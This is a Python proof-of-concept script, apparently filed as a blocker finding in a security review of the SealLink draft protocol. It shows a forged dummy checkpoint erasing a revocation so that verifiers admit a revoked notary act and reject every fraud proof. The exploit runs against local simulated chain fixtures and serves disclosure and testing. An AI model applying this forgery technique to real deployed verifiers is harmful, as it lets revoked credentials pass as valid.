#!/usr/bin/env python3
"""
PoC 02 (BLOCKER B-02): 2-Hop Dummy/Withheld 0x14 Checkpoint Enables Silent Revocation
Erasure Across Both Cold AND Stateful Verifiers With 100% Mode 2 / Mode 3 / Mode 4
Fraud Immunity.

Target: SealLink v1.0.0-draft.18 @ 4522c4baa63ca309034258e32f49db1fb4e2ef15
Exit 0 iff all exploits + negative controls reproduce cleanly.
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))
sys.path.insert(0, str(ROOT))

import build_draft11_suite as bd11
import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def run_b02_dummy_hop_revocation_erasure() -> None:
    """
    seallink_verifier.py:7870-7918, 8181-8271, 8414-8431, 8866-8893:
    1. Honest log publishes cp_1 (issues notary act X) and cp_2 (revokes X in batch_root + denials_root).
       Stateful verifier persists cp_2 (`max_seq=2`).
    2. Dishonest operator broadcasts T_dummy (`SLNK 0x14 || 00*32`, no preimage)
       spending (cp_2_tx, 1), then T_4 (`cp_4`, seq=4, denials_root=SMT_EMPTY_ROOT,
       checkpoints_root=MTH([cp_1, GARBAGE_2, GARBAGE_3])) spending (T_dummy, 1).
    3. BOTH cold AND stateful verifiers at max_seq=2 ADMIT cp_4 AND ADMIT revoked act X!
    4. Mode 2, Mode 3, AND Mode 4 fraud proofs all REFUSE CHAIN_FRAME_INVALID!
    """
    eco = bd11._build_log_ecosystem("d18-b02")
    cp1_env, cp1_tx = eco["cp1_env"], eco["cp1_tx"]
    iss_sk = eco["iss_role"]["sk"]
    seal_pol = eco["seal_pol"]
    seal_spk = rm._spk_hex(seal_pol)
    item_env = eco["item_env"]
    denial_key = eco["denial_key"]
    log_id = eco["log_id"]

    v = sv.Tier1Verifier(enabled_modules=sv.Tier1Verifier._VALID_MODULES)
    j_st = sv.FencedJournal(journal_id=_h32("b02-j-st"), chain_scope=("main", GENESIS_MAIN))

    ch1 = copy.deepcopy(eco["chain_at_cp1"])
    rm.normalize_chain_fixture(ch1)
    assert v.verify_log_checkpoint(cp1_env, cp1_tx, sv.ChainView(ch1), journal=j_st).verdict == "ADMIT"

    # Build cp_2 (seq=2) genuinely revoking item_env with rev1_env in batch_root & denials_root
    rev_leaf = sl.log_entry_digest(0x02, eco["rev1_ca"])
    b2_root, b2_proofs = sl.build_merkle_tree([rev_leaf])
    smt_entries_2 = {denial_key: eco["rev1_ca"]}
    rev_proof_cp2 = sl.smt_prove(smt_entries_2, denial_key)
    leaves_1 = [sl.ckpt_leaf(1, eco["cp1_sid"])]

    cp2_p = copy.deepcopy(cp1_env["payload"])
    cp2_p["seq"] = 2
    cp2_p["prev_checkpoint_id"] = eco["cp1_sid"]
    cp2_p["prev_log_outpoint"] = {"txid": cp1_tx, "vout": 1}
    cp2_p["batch_count"] = 1
    cp2_p["batch_root"] = b2_root
    cp2_p["cumulative_entries_count"] = cp1_env["payload"]["cumulative_entries_count"] + 1
    cp2_p["denials_root"] = sl.smt_root(smt_entries_2)
    cp2_p["checkpoints_root"] = sl.rfc9162_mth(leaves_1).hex()
    cp2_env = sl.sign_envelope(cp2_p, [iss_sk])
    cp2_ca = sl.content_addr(cp2_env)
    cp2_tx = _h32("b02-cp2-rev-tx")

    base_h = ch1["tip_height"]
    ch2 = copy.deepcopy(eco["chain_at_cp1"])
    f2 = sl.encode_opreturn(0x14, cp2_ca).hex()
    ch2["txs"][cp1_tx]["outputs"]["1"]["spent_by_txid"] = cp2_tx
    ch2["txs"][cp2_tx] = {
        "confirmed_height": base_h + 1,
        "inputs": [rm.make_policy_input(cp1_tx, 1, seal_pol)],
        "opreturn_hex": f2,
        "outputs": {
            "0": {"script_pubkey_hex": f2},
            "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000},
        },
    }
    rm.sync_chain_tip(ch2, base_h + 10)
    ch2_norm = copy.deepcopy(ch2)
    rm.normalize_chain_fixture(ch2_norm)

    # Stateful verifier persists cp_2 (`max_seq=2`)
    assert v.verify_log_checkpoint(cp2_env, cp2_tx, sv.ChainView(ch2_norm), journal=j_st).verdict == "ADMIT"
    assert j_st.log_heads[log_id]["max_seq"] == 2

    # Negative control: at cp_2, revoked notary act X is properly REFUSED LOG_ENTRY_REVOKED!
    ctx_cp2 = {
        "checkpoint": cp1_env,
        "checkpoint_txid": cp1_tx,
        "batch_proof": eco["b1_proof"],
        "head_checkpoint": cp2_env,
        "head_checkpoint_txid": cp2_tx,
        "checkpoints_proof": {"leaf_index": 0, "tree_size": 1, "hashes": []},
        "smt_proof": rev_proof_cp2,
        "state_record": eco["rev1_env"],
        "state_record_inclusion": {
            "batch_proof": b2_proofs[rev_leaf],
            "checkpoint": cp2_env,
            "checkpoint_txid": cp2_tx,
        },
    }
    r_ctrl_rev = v.verify_notary_act(item_env, None, sv.ChainView(ch2_norm), log_ctx=ctx_cp2, journal=copy.deepcopy(j_st))
    assert r_ctrl_rev.verdict == "REFUSE" and r_ctrl_rev.refusal_code == "LOG_ENTRY_REVOKED", f"Control failed: {r_ctrl_rev}"

    # EXPLOIT: Broadcast T_dummy (seq=3, OP_RETURN 0x14 || 00*32 with NO LogCheckpoint preimage!)
    # followed by T_4 (cp_4, seq=4, denials_root=SMT_EMPTY_ROOT, checkpoints_root=MTH([cp_1, GARBAGE_2, GARBAGE_3]))!
    ch4 = copy.deepcopy(ch2)
    t_dummy = _h32("b02-t-dummy-no-preimage")
    dummy_frame = sl.encode_opreturn(0x14, "00" * 32).hex()
    ch4["txs"][cp2_tx]["outputs"]["1"]["spent_by_txid"] = t_dummy
    ch4["txs"][t_dummy] = {
        "confirmed_height": base_h + 11,
        "inputs": [rm.make_policy_input(cp2_tx, 1, seal_pol)],
        "opreturn_hex": dummy_frame,
        "outputs": {
            "0": {"script_pubkey_hex": dummy_frame},
            "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000},
        },
    }

    leaves_forged = [
        sl.ckpt_leaf(1, eco["cp1_sid"]),
        sl.ckpt_leaf(2, _h32("GARBAGE-ERASES-CP2")),
        sl.ckpt_leaf(3, _h32("GARBAGE-DUMMY-HOP3")),
    ]
    cr_forged = sl.rfc9162_mth(leaves_forged).hex()
    cp1_in_cp4_proof = sl.rfc9162_inclusion_proof(leaves_forged, 0)
    cp2_in_cp4_proof = sl.rfc9162_inclusion_proof(leaves_forged, 1)
    cp4_p = copy.deepcopy(cp2_p)
    cp4_p["seq"] = 4
    cp4_p["prev_checkpoint_id"] = _h32("GARBAGE-DUMMY-HOP3")
    cp4_p["prev_log_outpoint"] = {"txid": t_dummy, "vout": 1}
    cp4_p["batch_count"] = 0
    cp4_p["batch_root"] = sl.EMPTY_BATCH_ROOT
    cp4_p["denials_root"] = sl.SMT_EMPTY_ROOT
    cp4_p["checkpoints_root"] = cr_forged
    cp4_env = sl.sign_envelope(cp4_p, [iss_sk])
    cp4_ca = sl.content_addr(cp4_env)
    cp4_tx = _h32("b02-cp4-tx")
    f4 = sl.encode_opreturn(0x14, cp4_ca).hex()
    ch4["txs"][t_dummy]["outputs"]["1"]["spent_by_txid"] = cp4_tx
    ch4["txs"][cp4_tx] = {
        "confirmed_height": base_h + 12,
        "inputs": [rm.make_policy_input(t_dummy, 1, seal_pol)],
        "opreturn_hex": f4,
        "outputs": {
            "0": {"script_pubkey_hex": f4},
            "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000},
        },
    }
    rm.sync_chain_tip(ch4, base_h + 22)
    rm.normalize_chain_fixture(ch4)
    chv4 = sv.ChainView(ch4)

    # 1. Cold verifier ADMITS cp_4 and ADMITS revoked notary act X!
    r_cold_cp4 = v.verify_log_checkpoint(cp4_env, cp4_tx, chv4)
    ctx_cp4 = {
        "checkpoint": cp1_env,
        "checkpoint_txid": cp1_tx,
        "batch_proof": eco["b1_proof"],
        "head_checkpoint": cp4_env,
        "head_checkpoint_txid": cp4_tx,
        "checkpoints_proof": cp1_in_cp4_proof,
        "smt_proof": sl.smt_prove({}, denial_key),
    }
    r_cold_act = v.verify_notary_act(item_env, None, chv4, log_ctx=ctx_cp4)

    # 2. Stateful verifier ALREADY AT max_seq=2 (having verified cp_2!) ALSO ADMITS cp_4 AND ADMITS revoked act X!
    r_st_act = v.verify_notary_act(item_env, None, chv4, log_ctx=ctx_cp4, journal=j_st)

    # 3. Attempt Mode 4 fraud proof using cp_2 as cp_prev (cannot supply preimage for t_dummy -> REFUSED!)
    fraud_m4 = {
        "cp_next": cp4_env,
        "cp_next_txid": cp4_tx,
        "cp_prev": cp2_env,
        "cp_prev_txid": cp2_tx,
        "fraud_mode": "invalid_checkpoint_chain",
        "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": eco["gen_op"],
        "log_id": log_id,
        "network": "main",
        "peaks": [sl.ckpt_leaf(1, eco["cp1_sid"]).hex()],
        "role": "notary",
        "type": "seallink-log-fraud/1",
    }
    r_m4 = v.verify_log_fraud(fraud_m4, chv4, journal=copy.deepcopy(j_st))

    # 4. Attempt Mode 3 fraud proof (cp_a=cp_2 -> cp_b=cp_4): cp_2 is NOT in cp_4.checkpoints_root -> REFUSED!
    fraud_m3 = {
        "checkpoints_proof": cp2_in_cp4_proof,
        "cp_a": cp2_env,
        "cp_a_txid": cp2_tx,
        "cp_b": cp4_env,
        "cp_b_txid": cp4_tx,
        "fraud_mode": "illegal_reversion",
        "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": eco["gen_op"],
        "log_id": log_id,
        "network": "main",
        "rec_a": eco["rev1_env"],
        "role": "notary",
        "smt_proof_a": rev_proof_cp2,
        "smt_proof_b": sl.smt_prove({}, denial_key),
        "type": "seallink-log-fraud/1",
    }
    r_m3 = v.verify_log_fraud(fraud_m3, chv4, journal=copy.deepcopy(j_st))

    # 5. Attempt Mode 2 fraud proof (revocation_omission on cp_2 -> cp_4): ALSO REFUSED!
    fraud_m2 = {
        "batch_proof": b2_proofs[rev_leaf],
        "checkpoints_proof": cp2_in_cp4_proof,
        "cp_a": cp2_env,
        "cp_a_txid": cp2_tx,
        "cp_b": cp4_env,
        "cp_b_txid": cp4_tx,
        "fraud_mode": "revocation_omission",
        "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": eco["gen_op"],
        "log_id": log_id,
        "network": "main",
        "revocation": eco["rev1_env"],
        "role": "notary",
        "smt_proof": sl.smt_prove({}, denial_key),
        "type": "seallink-log-fraud/1",
    }
    r_m2 = v.verify_log_fraud(fraud_m2, chv4, journal=copy.deepcopy(j_st))

    print("[B-02 - 2-Hop Dummy 0x14 Checkpoint Silent Revocation Erasure & Total Fraud Immunity]")
    print(f"  Control (at cp_2, revoked act X):         verdict={r_ctrl_rev.verdict}/{r_ctrl_rev.refusal_code}")
    print(f"  EXPLOIT Cold verify_log_checkpoint(cp_4): verdict={r_cold_cp4.verdict}")
    print(f"  EXPLOIT Cold revoked act X at cp_4:       verdict={r_cold_act.verdict}")
    print(f"  EXPLOIT Stateful (was at cp_2!) act X:    verdict={r_st_act.verdict}, new_head_seq={j_st.log_heads[log_id]['max_seq']}")
    print(f"  Mode 2 fraud attempt (cp_2 -> cp_4):      verdict={r_m2.verdict}/{r_m2.refusal_code}")
    print(f"  Mode 3 fraud attempt (cp_2 -> cp_4):      verdict={r_m3.verdict}/{r_m3.refusal_code}")
    print(f"  Mode 4 fraud attempt (cp_prev=cp_2):      verdict={r_m4.verdict}/{r_m4.refusal_code}")

    assert r_cold_cp4.verdict == "ADMIT"
    assert r_cold_act.verdict == "ADMIT"
    assert r_st_act.verdict == "ADMIT" and j_st.log_heads[log_id]["max_seq"] == 4
    assert r_m2.verdict == "REFUSE" and r_m2.refusal_code == "CHAIN_FRAME_INVALID"
    assert r_m3.verdict == "REFUSE" and r_m3.refusal_code == "CHAIN_FRAME_INVALID"
    assert r_m4.verdict == "REFUSE" and r_m4.refusal_code == "CHAIN_FRAME_INVALID"


if __name__ == "__main__":
    run_b02_dummy_hop_revocation_erasure()
    print("POC_02_REPRODUCED_OK")
